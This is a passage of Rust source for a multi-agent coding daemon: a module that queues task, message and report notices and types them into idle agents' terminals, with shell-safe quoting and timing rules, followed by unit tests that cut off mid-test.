//! Decides when the daemon types a notice into an idle agent's terminal.
//!
//! Pure bookkeeping: bus events go in through [`Nudges::note`], and [`Nudges::due`] says what to
//! paste where, given what each participant's pane looks like right now. The tokio side lives in
//! [`runner`].

pub(crate) mod guard;
pub(crate) mod runner;

use crate::agent_teams::launch::LaunchInput;
use daedalus_proto::ProgramState;
use daedalus_proto::agent_bus::{Board, Event, EventKind, Outcome, PERSON, TEAM};
use daedalus_proto::programs::{ProgramReadiness, StopKey};
use daedalus_proto::{AgentState, PaneId, WorkspaceId};
use std::collections::HashMap;
use std::time::{Duration, Instant};
use uuid::Uuid;

/// A participant's pane as the runner sees it at one moment.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) struct PaneView {
    pub pane: PaneId,
    pub generation: Uuid,
    pub program: Option<ProgramState>,
    pub last_output: Option<Instant>,
    pub generic: bool,
    /// The detected agent state is Idle.
    pub idle: bool,
    pub last_input: Option<Instant>,
    pub nudges: bool,
    /// Only known providers accept ongoing unattended nudges.
    pub client_known: bool,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum Delivery {
    Nudge {
        workspace: WorkspaceId,
        name: String,
        pane: PaneId,
        line: String,
    },
    Brief {
        workspace: WorkspaceId,
        name: String,
        pane: PaneId,
        text: String,
        launch: BriefLaunch,
    },
    BriefExpired {
        workspace: WorkspaceId,
        name: String,
        brief: String,
    },
}

/// Only a pane detected as Idle may be typed into.
pub(crate) fn is_idle(state: Option<AgentState>) -> bool {
    state == Some(AgentState::Idle)
}

/// No input reached the pane for `QUIET`, and its agent sits idle.
pub(crate) fn quiet(view: &PaneView, now: Instant) -> bool {
    view.idle
        && view
            .last_input
            .is_none_or(|input| now.saturating_duration_since(input) >= QUIET)
}

const QUIET: Duration = Duration::from_secs(10);
const WINDOW: Duration = Duration::from_secs(30);
const REACTION: Duration = Duration::from_secs(5 * 60);
const BRIEF_TIMEOUT: Duration = Duration::from_secs(2 * 60);
const LINE_LIMIT: usize = 300;
const GOAL_LIMIT: usize = 60;
const PREFIX: &str = "[daedalus] ";

/// Pending triggers and nudge history, per participant of each workspace.
#[derive(Default)]
pub(crate) struct Nudges {
    agents: HashMap<(WorkspaceId, String), Agent>,
    /// Goals of direct tasks seen being dispatched, to name them when they finish.
    goals: HashMap<(WorkspaceId, Uuid), String>,
}

#[derive(Default)]
struct Agent {
    /// Cleared on a new join, even if the same name reclaims the same pane.
    delivering: Option<(PaneId, Uuid)>,
    stop: Option<(PaneId, Uuid, StopKey)>,
    pending: Pending,
    brief: Option<Brief>,
    /// When a line or brief was last handed out, for the 30 second window.
    last_attempt: Option<Instant>,
    /// When the last delivered nudge went out, to wait for the agent's reaction.
    last_nudge: Option<Instant>,
    /// The agent left Idle at a tick after `last_nudge`. Raw output does not count: the
    /// terminal echoing the pasted line is output too.
    worked: bool,
    /// What the last delivery took, restored when its paste fails.
    in_flight: Option<InFlight>,
}

#[derive(Default)]
struct Pending {
    tasks: Vec<TaskTrigger>,
    /// The sender of each unread message, in arrival order.
    messages: Vec<(u64, String)>,
    sent_back: bool,
    reports: Vec<Report>,
}

struct TaskTrigger {
    id: Option<Uuid>,
    from: String,
    title: String,
}

struct Report {
    who: String,
    /// The goal or plan task ID, when known. A teammate's free-text result is never echoed.
    title: Option<String>,
    outcome: Outcome,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub(crate) struct BriefLaunch {
    pub generation: Uuid,
    pub input: LaunchInput,
}

impl BriefLaunch {
    fn matches(self, view: PaneView) -> bool {
        view.generation == self.generation
            && (view.client_known || (view.generic && self.input.readiness.is_some()))
    }

    fn ready(self, view: PaneView, since: Instant, now: Instant) -> bool {
        if view
            .last_input
            .is_some_and(|t| now.saturating_duration_since(t) < QUIET)
            || matches!(
                view.program,
                Some(ProgramState::Working | ProgramState::Blocked | ProgramState::Error)
            )
        {
            return false;
        }
        match self.input.readiness {
            None => view.idle,
            Some(ProgramReadiness::Status) => view.program == Some(ProgramState::Idle),
            Some(ProgramReadiness::Quiet) => {
                now.saturating_duration_since(view.last_output.unwrap_or(since)) >= QUIET
            }
        }
    }
}

struct Brief {
    launch: BriefLaunch,
    pane: PaneId,
    text: String,
    /// When `due` first saw it; the two minutes count from there.
    since: Option<Instant>,
}

struct InFlight {
    pending: Pending,
    last_nudge: Option<Instant>,
    worked: bool,
}

impl Pending {
    fn is_empty(&self) -> bool {
        self.tasks.is_empty()
            && self.messages.is_empty()
            && !self.sent_back
            && self.reports.is_empty()
    }

    /// Puts `earlier` back in front of what arrived since.
    fn restore(&mut self, earlier: Pending) {
        let later = std::mem::replace(self, earlier);
        self.tasks.extend(later.tasks);
        self.messages.extend(later.messages);
        self.sent_back |= later.sent_back;
        self.reports.extend(later.reports);
    }

    fn line(&self) -> String {
        let mut clauses = Vec::new();
        if let Some(first) = self.tasks.first() {
            clauses.push(format!(
                "New task from {}: {}{}.",
                first.from,
                quote(&first.title),
                more(self.tasks.len() - 1, "task")
            ));
        }
        if self.sent_back {
            clauses.push("Plan sent back.".to_owned());
        }
        if let Some(first) = self.reports.first() {
            clauses.push(format!(
                "{} reported {} ({}){}.",
                first.who,
                first
                    .title
                    .as_deref()
                    .map_or_else(|| "a task".to_owned(), quote),
                first.outcome.label().to_lowercase(),
                more(self.reports.len() - 1, "result")
            ));
        }
        if !self.messages.is_empty() {
            let mut senders: Vec<&str> = Vec::new();
            for (_, sender) in &self.messages {
                if !senders.contains(&sender.as_str()) {
                    senders.push(sender);
                }
            }
            let count = self.messages.len();
            clauses.push(format!(
                "{count} new message{} ({}).",
                if count == 1 { "" } else { "s" },
                senders.join(", ")
            ));
        }
        let run = if !self.tasks.is_empty() {
            " Run: dae next"
        } else if !self.sent_back && self.reports.is_empty() {
            " Run: dae inbox"
        } else {
            " Run: dae team"
        };
        let budget = LINE_LIMIT - PREFIX.len() - run.len();
        format!("{PREFIX}{}{run}", cut(&clauses.join(" "), budget))
    }
}

fn more(count: usize, noun: &str) -> String {
    match count {
        0 => String::new(),
        1 => format!(" and 1 more {noun}"),
        _ => format!(" and {count} more {noun}s"),
    }
}

/// Free text made inert inside double quotes typed at a shell: `$`, backticks, `\` and the
/// history `!` are dropped, and `"` becomes `'` so the text cannot close the quotes.
pub(crate) fn shell_quotable(text: &str) -> String {
    text.chars()
        .filter(|c| !matches!(c, '$' | '`' | '\\' | '!'))
        .map(|c| if c == '"' { '\'' } else { c })
        .collect()
}

/// One line of at most `GOAL_LIMIT` characters, in double quotes, with [`shell_quotable`] text.
pub(crate) fn quote(text: &str) -> String {
    let safe = shell_quotable(text);
    let flat = safe.split_whitespace().collect::<Vec<_>>().join(" ");
    format!("\"{}\"", cut(&flat, GOAL_LIMIT))
}

fn cut(text: &str, limit: usize) -> String {
    if text.chars().count() <= limit {
        return text.to_owned();
    }
    let mut kept: String = text.chars().take(limit - 1).collect();
    kept.truncate(kept.trim_end().len());
    kept.push('…');
    kept
}

impl Nudges {
    /// Takes in bus events from one write, with the board and lead as they stand after it.
    pub(crate) fn note(
        &mut self,
        workspace: WorkspaceId,
        events: &[Event],
        board: &Board,
        lead: Option<&str>,
    ) {
        for event in events {
            match &event.kind {
                EventKind::TaskDispatched { task } => {
                    self.goals.insert((workspace, task.id), task.goal.clone());
                    self.agent(workspace, &task.to)
                        .pending
                        .tasks
                        .push(TaskTrigger {
                            id: Some(task.id),
                            from: task.from.clone(),
                            title: task.goal.clone(),
                        });
                }
                EventKind::PlanTaskReady {
                    task_id, assignee, ..
                } => self
                    .agent(workspace, assignee)
                    .pending
                    .tasks
                    .push(TaskTrigger {
                        id: None,
                        from: lead.unwrap_or("lead").to_owned(),
                        title: task_id.clone(),
                    }),
                // The person reads messages on the board; nobody is nudged for them.
                EventKind::Message { to, .. } if to == PERSON => {}
                EventKind::Message { from, to, .. } if to == TEAM => {
                    for member in &board.participants {
                        if &member.name != from {
                            self.agent(workspace, &member.name)
                                .pending
                                .messages
                                .push((event.sequence, from.clone()));
                        }
                    }
                }
                EventKind::Message { from, to, .. } if from != to => {
                    self.agent(workspace, to)
                        .pending
                        .messages
                        .push((event.sequence, from.clone()));
                }
                EventKind::TaskClaimed { name, .. } => self.task_claimed(workspace, name),
                EventKind::TaskCancelled { task, to, .. } => {
                    self.goals.remove(&(workspace, *task));
                    self.agent(workspace, to)
                        .pending
                        .tasks
                        .retain(|trigger| trigger.id != Some(*task));
                }
                EventKind::TaskFinished {
                    name,
                    task,
                    outcome,
                    ..
                } => {
                    let title = self.goals.remove(&(workspace, *task));
                    if let Some(lead) = lead.filter(|lead| lead != name) {
                        self.agent(workspace, lead).pending.reports.push(Report {
                            who: name.clone(),
                            title,
                            outcome: *outcome,
                        });
                    }
                }
                EventKind::PlanSentBack { lead, .. } => {
                    self.agent(workspace, lead).pending.sent_back = true;
                }
                EventKind::PlanTaskReported {
                    task_id,
                    assignee,
                    lead,
                    outcome,
                    ..
                } if lead != assignee => {
                    self.agent(workspace, lead).pending.reports.push(Report {
                        who: assignee.clone(),
                        title: Some(task_id.clone()),
                        outcome: *outcome,
                    });
                }
                EventKind::Joined { name, .. } => {
                    self.agent(workspace, name).delivering = None;
                }
                EventKind::ParticipantLeft { name } => {
                    self.agents.remove(&(workspace, name.clone()));
                }
                _ => {}
            }
        }
        // Whoever is no longer on the board has nobody to nudge.
        self.agents.retain(|(space, name), _| {
            *space != workspace || board.participants.iter().any(|member| &member.name == name)
        });
    }

    /// Types `text` into `pane` once it is quiet, or gives up after two minutes.
    pub(crate) fn queue_brief(
        &mut self,
        workspace: WorkspaceId,
        name: &str,
        pane: PaneId,
        text: String,
        launch: BriefLaunch,
    ) {
        let agent = self.agent(workspace, name);
        agent.stop = launch
            .input
            .stop_key
            .map(|key| (pane, launch.generation, key));
        agent.brief = Some(Brief {
            launch,
            pane,
            text,
            since: None,
        });
    }

    pub(crate) fn delivering(
        &self,
        workspace: WorkspaceId,
        name: &str,
        pane: PaneId,
        generation: Uuid,
    ) -> bool {
        self.agents
            .get(&(workspace, name.to_owned()))
            .is_some_and(|agent| agent.delivering == Some((pane, generation)))
    }

    fn finish_brief(
        &mut self,
        workspace: WorkspaceId,
        name: &str,
        pane: PaneId,
        generation: Uuid,
    ) -> bool {
        if !self.delivering(workspace, name, pane, generation) {
            return false;
        }
        self.agent(workspace, name).delivering = None;
        true
    }

    pub(crate) fn stop_key(
        &self,
        workspace: WorkspaceId,
        name: &str,
        pane: PaneId,
    ) -> Option<(Uuid, StopKey)> {
        let (target, generation, key) = self.agents.get(&(workspace, name.to_owned()))?.stop?;
        (target == pane).then_some((generation, key))
    }

    /// Acknowledge only the page read, including messages a failed paste could restore.
    pub(crate) fn inbox_read(&mut self, workspace: WorkspaceId, name: &str, cursor: u64) {
        if let Some(agent) = self.agents.get_mut(&(workspace, name.to_owned())) {
            let unread = |(sequence, _): &(u64, String)| *sequence > cursor;
            agent.pending.messages.retain(unread);
            if let Some(flight) = &mut agent.in_flight {
                flight.pending.messages.retain(unread);
            }
        }
    }

    /// The participant claimed work, so pending task news is stale.
    pub(crate) fn task_claimed(&mut self, workspace: WorkspaceId, name: &str) {
        if let Some(agent) = self.agents.get_mut(&(workspace, name.to_owned())) {
            agent.pending.tasks.clear();
        }
    }

    /// The paste of the last delivery to `name` failed: keep it for the next window.
    pub(crate) fn failed(&mut self, workspace: WorkspaceId, name: &str) {
        let Some(agent) = self.agents.get_mut(&(workspace, name.to_owned())) else {
            return;
        };
        let Some(flight) = agent.in_flight.take() else {
            return;
        };
        agent.pending.restore(flight.pending);
        agent.last_nudge = flight.last_nudge;
        agent.worked = flight.worked;
    }

    /// Forgets a workspace that closed.
    pub(crate) fn forget(&mut self, workspace: WorkspaceId) {
        self.agents.retain(|(space, _), _| *space != workspace);
        self.goals.retain(|(space, _), _| *space != workspace);
    }

    /// Participants with something to deliver, or whose reaction to a nudge is still awaited.
    pub(crate) fn waiting(&self, now: Instant) -> Vec<(WorkspaceId, String)> {
        self.agents
            .iter()
            .filter(|(_, agent)| {
                agent.brief.is_some()
                    || !agent.pending.is_empty()
                    || !agent.worked
                        && agent
                            .last_nudge
                            .is_some_and(|last| now.saturating_duration_since(last) < REACTION)
            })
            .map(|(key, _)| key.clone())
            .collect()
    }

    /// Without foreground verification, keep briefs available for manual
    /// delivery and discard only the notification triggers, never inbox data.
    fn without_foreground(&mut self) -> Vec<Delivery> {
        self.agents
            .iter_mut()
            .filter_map(|((workspace, name), agent)| {
                agent.pending = Pending::default();
                agent.brief.take().map(|brief| Delivery::BriefExpired {
                    workspace: *workspace,
                    name: name.clone(),
                    brief: brief.text,
                })
            })
            .collect()
    }

    /// What to paste now. `pane` resolves a participant's online pane, or `None`.
    pub(crate) fn due(
        &mut self,
        now: Instant,
        pane: &dyn Fn(WorkspaceId, &str) -> Option<PaneView>,
    ) -> Vec<Delivery> {
        let mut deliveries = Vec::new();
        for ((workspace, name), agent) in &mut self.agents {
            let (workspace, name) = (*workspace, name.clone());
            let view = pane(workspace, &name);
            if agent.last_nudge.is_some() && view.is_some_and(|view| !view.idle) {
                agent.worked = true;
            }
            // A generic launch accepts only its own first task, never ongoing nudges.
            if view.is_some_and(|v| !v.client_known) {
                agent.pending = Pending::default();
            }
            if view.is_some_and(|v| agent.brief.as_ref().is_some_and(|b| !b.launch.matches(v))) {
                if let Some(brief) = agent.brief.take() {
                    deliveries.push(Delivery::BriefExpired {
                        workspace,
                        name: name.clone(),
                        brief: brief.text,
                    });
                }
                agent.pending = Pending::default();
                continue;
            }
            if let Some(brief) = &mut agent.brief {
                let since = *brief.since.get_or_insert(now);
                if now.saturating_duration_since(since) < BRIEF_TIMEOUT
                    && let Some(view) = view.filter(|view| {
                        view.pane == brief.pane && brief.launch.ready(*view, since, now)
                    })
                {
                    let brief = agent.brief.take().expect("brief is pending");
                    agent.delivering = Some((view.pane, brief.launch.generation));
                    deliveries.push(Delivery::Brief {
                        workspace,
                        name,
                        pane: view.pane,
                        text: brief.text,
                        launch: brief.launch,
                    });
                    // A first task is consumed even if the PTY only accepted part of it.
                    agent.in_flight = None;
                    agent.last_attempt = Some(now);
                    agent.last_nudge = Some(now);
                    agent.worked = false;
                    continue;
                }
                if now.saturating_duration_since(since) >= BRIEF_TIMEOUT {
                    let brief = agent.brief.take().expect("brief is pending");
                    deliveries.push(Delivery::BriefExpired {
                        workspace,
                        name: name.clone(),
                        brief: brief.text,
                    });
                }
                continue;
            }
            if agent.pending.is_empty() {
                continue;
            }
            let Some(view) = view.filter(|view| view.nudges && quiet(view, now)) else {
                continue;
            };
            if agent
                .last_attempt
                .is_some_and(|last| now.saturating_duration_since(last) < WINDOW)
            {
                continue;
            }
            if !agent.worked
                && agent
                    .last_nudge
                    .is_some_and(|last| now.saturating_duration_since(last) < REACTION)
            {
                continue;
            }
            let pending = std::mem::take(&mut agent.pending);
            deliveries.push(Delivery::Nudge {
                workspace,
                name,
                pane: view.pane,
                line: pending.line(),
            });
            agent.in_flight = Some(InFlight {
                pending,
                last_nudge: agent.last_nudge,
                worked: agent.worked,
            });
            agent.last_attempt = Some(now);
            agent.last_nudge = Some(now);
            agent.worked = false;
        }
        deliveries
    }

    fn agent(&mut self, workspace: WorkspaceId, name: &str) -> &mut Agent {
        self.agents.entry((workspace, name.to_owned())).or_default()
    }

    /// The brief waiting to be typed for `name`, and the pane it goes to.
    #[cfg(all(test, unix))]
    pub(crate) fn queued_brief(
        &self,
        workspace: WorkspaceId,
        name: &str,
    ) -> Option<(PaneId, &str)> {
        self.agents
            .get(&(workspace, name.to_owned()))
            .and_then(|agent| agent.brief.as_ref())
            .map(|brief| (brief.pane, brief.text.as_str()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use daedalus_proto::agent_bus::{Participant, Task};

    fn secs(seconds: u64) -> Duration {
        Duration::from_secs(seconds)
    }

    fn board(members: &[(&str, PaneId)]) -> Board {
        Board {
            orchestrator: Some("lead".into()),
            participants: members
                .iter()
                .map(|(name, pane)| Participant {
                    name: (*name).into(),
                    pane: *pane,
                    online: true,
                    client: None,
                    model: None,
                    nudges: true,
                    last_output_at: None,
                    role: None,
                    auto_approve: false,
                    branch: None,
                    agent_state: None,
                    last_line: None,
                })
                .collect(),
            ..Board::default()
        }
    }

    fn events(kinds: Vec<EventKind>) -> Vec<Event> {
        kinds
            .into_iter()
            .enumerate()
            .map(|(index, kind)| Event {
                sequence: index as u64 + 1,
                at_ms: 0,
                kind,
            })
            .collect()
    }

    fn task(to: &str, goal: &str) -> Task {
        Task {
            id: Uuid::new_v4(),
            from: "lead".into(),
            to: to.into(),
            goal: goal.into(),
            done_when: "done".into(),
            artifacts: Vec::new(),
            claimed: false,
            created_at_ms: 0,
            claimed_at_ms: None,
        }
    }

    fn dispatched(to: &str, goal: &str) -> EventKind {
        EventKind::TaskDispatched {
            task: task(to, goal),
        }
    }

    fn message(from: &str, to: &str) -> EventKind {
        EventKind::Message {
            from: from.into(),
            to: to.into(),
            text: "hello".into(),
        }
    }

    fn quiet(pane: PaneId) -> PaneView {
        PaneView {
            pane,
            idle: true,
            last_input: None,
            nudges: true,
            client_known: true,
            generation: Uuid::nil(),
            generic: false,
            last_output: None,
            program: None,
        }
    }

    fn shell(pane: PaneId) -> PaneView {
        PaneView {
            client_known: false,
            ..quiet(pane)
        }
    }

    fn busy(pane: PaneId) -> PaneView {
        PaneView {
            idle: false,
            ..quiet(pane)
        }
    }

    fn views(list: &[(&str, PaneView)]) -> impl Fn(WorkspaceId, &str) -> Option<PaneView> {
        let map: HashMap<String, PaneView> = list
            .iter()
            .map(|(name, view)| ((*name).to_owned(), *view))
            .collect();
        move |_, name| map.get(name).copied()
    }

    fn lines(deliveries: Vec<Delivery>) -> Vec<String> {
        deliveries
            .into_iter()
            .map(|delivery| match delivery {
                Delivery::Nudge { line, .. } => line,
                other => panic!("expected a nudge, got {other:?}"),
            })
            .collect()
    }

    struct Bench {
        workspace: WorkspaceId,
        builder: PaneId,
        board: Board,
        nudges: Nudges,
    }

    impl Bench {
        fn new() -> Self {
            let builder = PaneId::new();
            Self {
                workspace: WorkspaceId::new(),
                builder,
                board: board(&[
                    ("lead", PaneId::new()),
                    ("builder", builder),
                    ("reviewer", PaneId::new()),
                ]),
                nudges: Nudges::default(),
            }
        }

        fn note(&mut self, kinds: Vec<EventKind>) {
            self.nudges
                .note(self.workspace, &events(kinds), &self.board, Some("lead"));
        }

        fn due(&mut self, now: Instant, view: PaneView) -> Vec<String> {
            lines(self.nudges.due(now, &views(&[("builder", view)])))
        }
    }

    const TASK_AND_MESSAGES: &str = "[daedalus] New task from lead: \"Pin the drag anchor\". 2 new messages (lead, reviewer). Run: dae next";
    const ONE_MESSAGE: &str = "[daedalus] 1 new message (lead). Run: dae inbox";

    #[test]
    fn an_idle_quiet_agent_gets_one_line_for_a_task_and_two_messages() {
        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Pin the drag anchor"),
            message("lead", "builder"),
            message("reviewer", "builder"),
        ]);
        let t0 = Instant::now();
        let deliveries = bench
            .nudges
            .due(t0, &views(&[("builder", quiet(bench.builder))]));
        assert_eq!(
            deliveries,
            [Delivery::Nudge {
                workspace: bench.workspace,
                name: "builder".into(),
                pane: bench.builder,
                line: TASK_AND_MESSAGES.into(),
            }]
        );
        assert!(bench.due(t0 + secs(600), quiet(bench.builder)).is_empty());
    }

    #[test]
    fn a_team_message_nudges_every_idle_agent_but_the_sender() {
        let mut bench = Bench::new();
        let [lead, reviewer] = ["lead", "reviewer"].map(|name| {
            bench
                .board
                .participants
                .iter()
                .find(|member| member.name == name)
                .unwrap()
                .pane
        });
        bench.note(vec![message("lead", TEAM)]);
        let mut nudged: Vec<_> = bench
            .nudges
            .due(
                Instant::now(),
                &views(&[
                    ("lead", quiet(lead)),
                    ("builder", quiet(bench.builder)),
                    ("reviewer", quiet(reviewer)),
                ]),
            )
            .into_iter()
            .map(|delivery| match delivery {
                Delivery::Nudge { name, line, .. } => (name, line),
                other => panic!("expected a nudge, got {other:?}"),
            })
            .collect();
        nudged.sort();
        assert_eq!(
            nudged,
            [
                ("builder".to_owned(), ONE_MESSAGE.to_owned()),
                ("reviewer".to_owned(), ONE_MESSAGE.to_owned()),
            ]
        );
    }

    #[test]
    fn a_message_to_the_person_nudges_nobody() {
        let mut bench = Bench::new();
        bench.note(vec![message("builder", PERSON), message("lead", PERSON)]);
        assert!(bench.nudges.waiting(Instant::now()).is_empty());
        assert!(bench.due(Instant::now(), quiet(bench.builder)).is_empty());
    }

    #[test]
    fn messages_alone_point_to_dae_inbox() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        assert_eq!(
            bench.due(Instant::now(), quiet(bench.builder)),
            [ONE_MESSAGE]
        );

        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "A"),
            dispatched("builder", "B"),
            message("lead", "builder"),
        ]);
        assert_eq!(
            bench.due(Instant::now(), quiet(bench.builder)),
            [
                "[daedalus] New task from lead: \"A\" and 1 more task. 1 new message (lead). Run: dae next"
            ]
        );
    }

    #[test]
    fn a_long_goal_is_cut_to_fit_one_line() {
        let mut bench = Bench::new();
        let goal = format!("Fix\nthe {}", "drag anchor ".repeat(40));
        bench.note(vec![dispatched("builder", &goal)]);
        let line = bench.due(Instant::now(), quiet(bench.builder)).remove(0);
        assert!(line.chars().count() <= 300, "{line}");
        assert!(!line.contains('\n'));
        assert!(line.starts_with("[daedalus] New task from lead: \"Fix the drag anchor"));
        assert!(line.contains("…\""));
        assert!(line.ends_with(". Run: dae next"));
    }

    #[test]
    fn nothing_is_sent_while_thinking_waiting_for_approval_or_in_error() {
        for state in [
            AgentState::Thinking,
            AgentState::WaitingForApproval,
            AgentState::Error,
        ] {
            assert!(!is_idle(Some(state)), "{state:?}");
        }
        assert!(!is_idle(None));
        assert!(is_idle(Some(AgentState::Idle)));

        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        let busy = PaneView {
            idle: false,
            ..quiet(bench.builder)
        };
        assert!(bench.due(t0, busy).is_empty());
        assert!(bench.due(t0 + secs(600), busy).is_empty());
        assert!(bench.nudges.due(t0 + secs(600), &views(&[])).is_empty());
        assert_eq!(
            bench.due(t0 + secs(602), quiet(bench.builder)),
            [ONE_MESSAGE]
        );
    }

    #[test]
    fn a_keystroke_in_the_last_ten_seconds_holds_the_nudge_back() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        let typing = PaneView {
            last_input: Some(t0 + secs(31)),
            ..quiet(bench.builder)
        };
        // Thirty seconds after the trigger is no excuse to type over a person.
        assert!(bench.due(t0 + secs(40), typing).is_empty());
        assert!(
            bench
                .due(t0 + secs(41) - Duration::from_millis(1), typing)
                .is_empty()
        );
        assert_eq!(bench.due(t0 + secs(41), typing), [ONE_MESSAGE]);
    }

    #[test]
    fn a_second_trigger_within_thirty_seconds_waits_for_the_window() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        assert_eq!(bench.due(t0, quiet(bench.builder)), [ONE_MESSAGE]);
        assert!(bench.due(t0 + secs(5), busy(bench.builder)).is_empty());
        bench.note(vec![message("reviewer", "builder")]);
        assert!(bench.due(t0 + secs(10), quiet(bench.builder)).is_empty());
        assert!(bench.due(t0 + secs(29), quiet(bench.builder)).is_empty());
        assert_eq!(
            bench.due(t0 + secs(30), quiet(bench.builder)),
            ["[daedalus] 1 new message (reviewer). Run: dae inbox"]
        );
    }

    #[test]
    fn after_a_nudge_nothing_more_until_the_agent_works_or_five_minutes() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        // Working before the nudge says nothing about the agent reacting to it.
        assert!(bench.due(t0 - secs(1), busy(bench.builder)).is_empty());
        assert_eq!(bench.due(t0, quiet(bench.builder)), [ONE_MESSAGE]);
        bench.note(vec![message("lead", "builder")]);
        assert!(bench.due(t0 + secs(40), quiet(bench.builder)).is_empty());
        assert!(bench.due(t0 + secs(299), quiet(bench.builder)).is_empty());
        assert_eq!(
            bench.due(t0 + secs(300), quiet(bench.builder)),
            [ONE_MESSAGE]
        );

        let t1 = t0 + secs(300);
        bench.note(vec![message("lead", "builder")]);
        assert!(bench.due(t1 + secs(40), quiet(bench.builder)).is_empty());
        // The agent starts working on its own tick, then settles back to Idle.
        assert!(bench.due(t1 + secs(42), busy(bench.builder)).is_empty());
        assert_eq!(
            bench.due(t1 + secs(54), quiet(bench.builder)),
            [ONE_MESSAGE]
        );
    }

    #[test]
    fn the_echo_of_a_nudge_is_not_a_reaction() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        assert_eq!(bench.due(t0, quiet(bench.builder)), [ONE_MESSAGE]);
        // The terminal draws the pasted line a few milliseconds later. That output is not
        // part of the view at all: the agent stays Idle, so nothing says it reacted.
        assert!(
            bench
                .due(t0 + Duration::from_millis(5), quiet(bench.builder))
                .is_empty()
        );
        assert!(bench.due(t0 + secs(2), quiet(bench.builder)).is_empty());
        bench.note(vec![message("reviewer", "builder")]);
        assert!(bench.due(t0 + secs(31), quiet(bench.builder)).is_empty());
        assert!(bench.due(t0 + secs(299), quiet(bench.builder)).is_empty());
        assert_eq!(
            bench.due(t0 + secs(300), quiet(bench.builder)),
            ["[daedalus] 1 new message (reviewer). Run: dae inbox"]
        );
    }

    #[test]
    fn failed_delivery_restores_only_messages_past_the_read_cursor() {
        let mut bench = Bench::new();
        let now = Instant::now();
        bench.note(vec![message("lead", TEAM), message("reviewer", "builder")]);
        assert_eq!(bench.due(now, quiet(bench.builder)).len(), 1);
        bench.nudges.inbox_read(bench.workspace, "builder", 1);
        bench.nudges.failed(bench.workspace, "builder");
        assert_eq!(
            bench.due(now + WINDOW, quiet(bench.builder)),
            ["[daedalus] 1 new message (reviewer). Run: dae inbox"]
        );
    }

    impl Nudges {
        pub(crate) fn seed_idle_task(&mut self, workspace: WorkspaceId) {
            let mut work = task("builder", "pending");
            // Reuse an ID across workspaces to check isolation.
            work.id = Uuid::nil();
            self.note(
                workspace,
                &events(vec![
                    EventKind::TaskDispatched { task: work },
                    EventKind::TaskClaimed {
                        name: "builder".into(),
                        task: Uuid::nil(),
                    },
                ]),
                &board(&[("builder", PaneId::new())]),
                None,
            );
        }

        pub(crate) fn assert_idle_task(&self, workspace: WorkspaceId, present: bool) {
            assert_eq!(
                self.agents.contains_key(&(workspace, "builder".into())),
                present
            );
            assert_eq!(self.goals.contains_key(&(workspace, Uuid::nil())), present);
        }
    }

    #[test]
    fn reading_the_inbox_or_claiming_clears_pending_triggers() {
        let mut bench = Bench::new();
        let work = task("builder", "Pin the drag anchor");
        let id = work.id;
        bench.note(vec![
            EventKind::TaskDispatched { task: work },
            message("lead", "builder"),
        ]);
        bench.nudges.inbox_read(bench.workspace, "builder", 2);
        let t0 = Instant::now();
        assert_eq!(
            bench.due(t0, quiet(bench.builder)),
            ["[daedalus] New task from lead: \"Pin the drag anchor\". Run: dae next"]
        );

        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Pin the drag anchor"),
            message("lead", "builder"),
            EventKind::TaskClaimed {
                name: "builder".into(),
                task: id,
            },
        ]);
        assert_eq!(bench.due(t0, quiet(bench.builder)), [ONE_MESSAGE]);

        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Pin the drag anchor"),
            message("lead", "builder"),
            EventKind::TaskClaimed {
                name: "builder".into(),
                task: id,
            },
        ]);
        bench.nudges.inbox_read(bench.workspace, "builder", 2);
        assert!(bench.due(t0, quiet(bench.builder)).is_empty());
    }

    #[test]
    fn a_cancelled_task_is_not_announced() {
        let mut bench = Bench::new();
        let work = task("builder", "Pin the drag anchor");
        let id = work.id;
        bench.note(vec![
            EventKind::TaskDispatched { task: work },
            EventKind::TaskCancelled {
                by: "lead".into(),
                task: id,
                to: "builder".into(),
            },
        ]);
        assert!(bench.due(Instant::now(), quiet(bench.builder)).is_empty());
    }

    #[test]
    fn nudges_off_sends_nothing_and_on_again_resumes() {
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        let t0 = Instant::now();
        let off = PaneView {
            nudges: false,
            ..quiet(bench.builder)
        };
        assert!(bench.due(t0, off).is_empty());
        assert!(bench.due(t0 + secs(600), off).is_empty());
        assert_eq!(
            bench.due(t0 + secs(602), quiet(bench.builder)),
            [ONE_MESSAGE]
        );
    }

    #[test]
    fn a_participant_who_left_loses_pending_triggers_and_a_reused_pane_gets_nothing() {
        let mut bench = Bench::new();
        bench.note(vec![
            dispatched("builder", "Pin the drag anchor"),
            message("lead", "builder"),
        ]);
        bench
            .board
            .participants
            .retain(|member| member.name != "builder");
        bench.note(vec![EventKind::ParticipantLeft {
            name: "builder".into(),
        }]);
        bench.board.participants.push(Participant {
            name: "reviewer-2".into(),
            pane: bench.builder,
            online: true,
            client: None,
            model: None,
            nudges: true,
            last_output_at: None,
            role: None,
            auto_approve: false,
            branch: None,
            agent_state: None,
            last_line: None,
        });
        bench.note(vec![EventKind::Joined {
            name: "reviewer-2".into(),
            pane: bench.builder,
        }]);
        let deliveries = bench.nudges.due(
            Instant::now(),
            &views(&[
                ("builder", quiet(bench.builder)),
                ("reviewer-2", quiet(bench.builder)),
            ]),
        );
        assert!(deliveries.is_empty(), "{deliveries:?}");

        // A name missing from the board loses its triggers even without the event.
        let mut bench = Bench::new();
        bench.note(vec![message("lead", "builder")]);
        bench
            .board
            .participants
            .retain(|member| member.name != "builder");
        bench.note(vec![]);
        assert!(bench.due(Instant::now(), quiet(bench.builder)).is_empty());
    }

    #[test]
    fn template_ready_once_waits_for_the_selected_signal_and_rejects_replacement() {
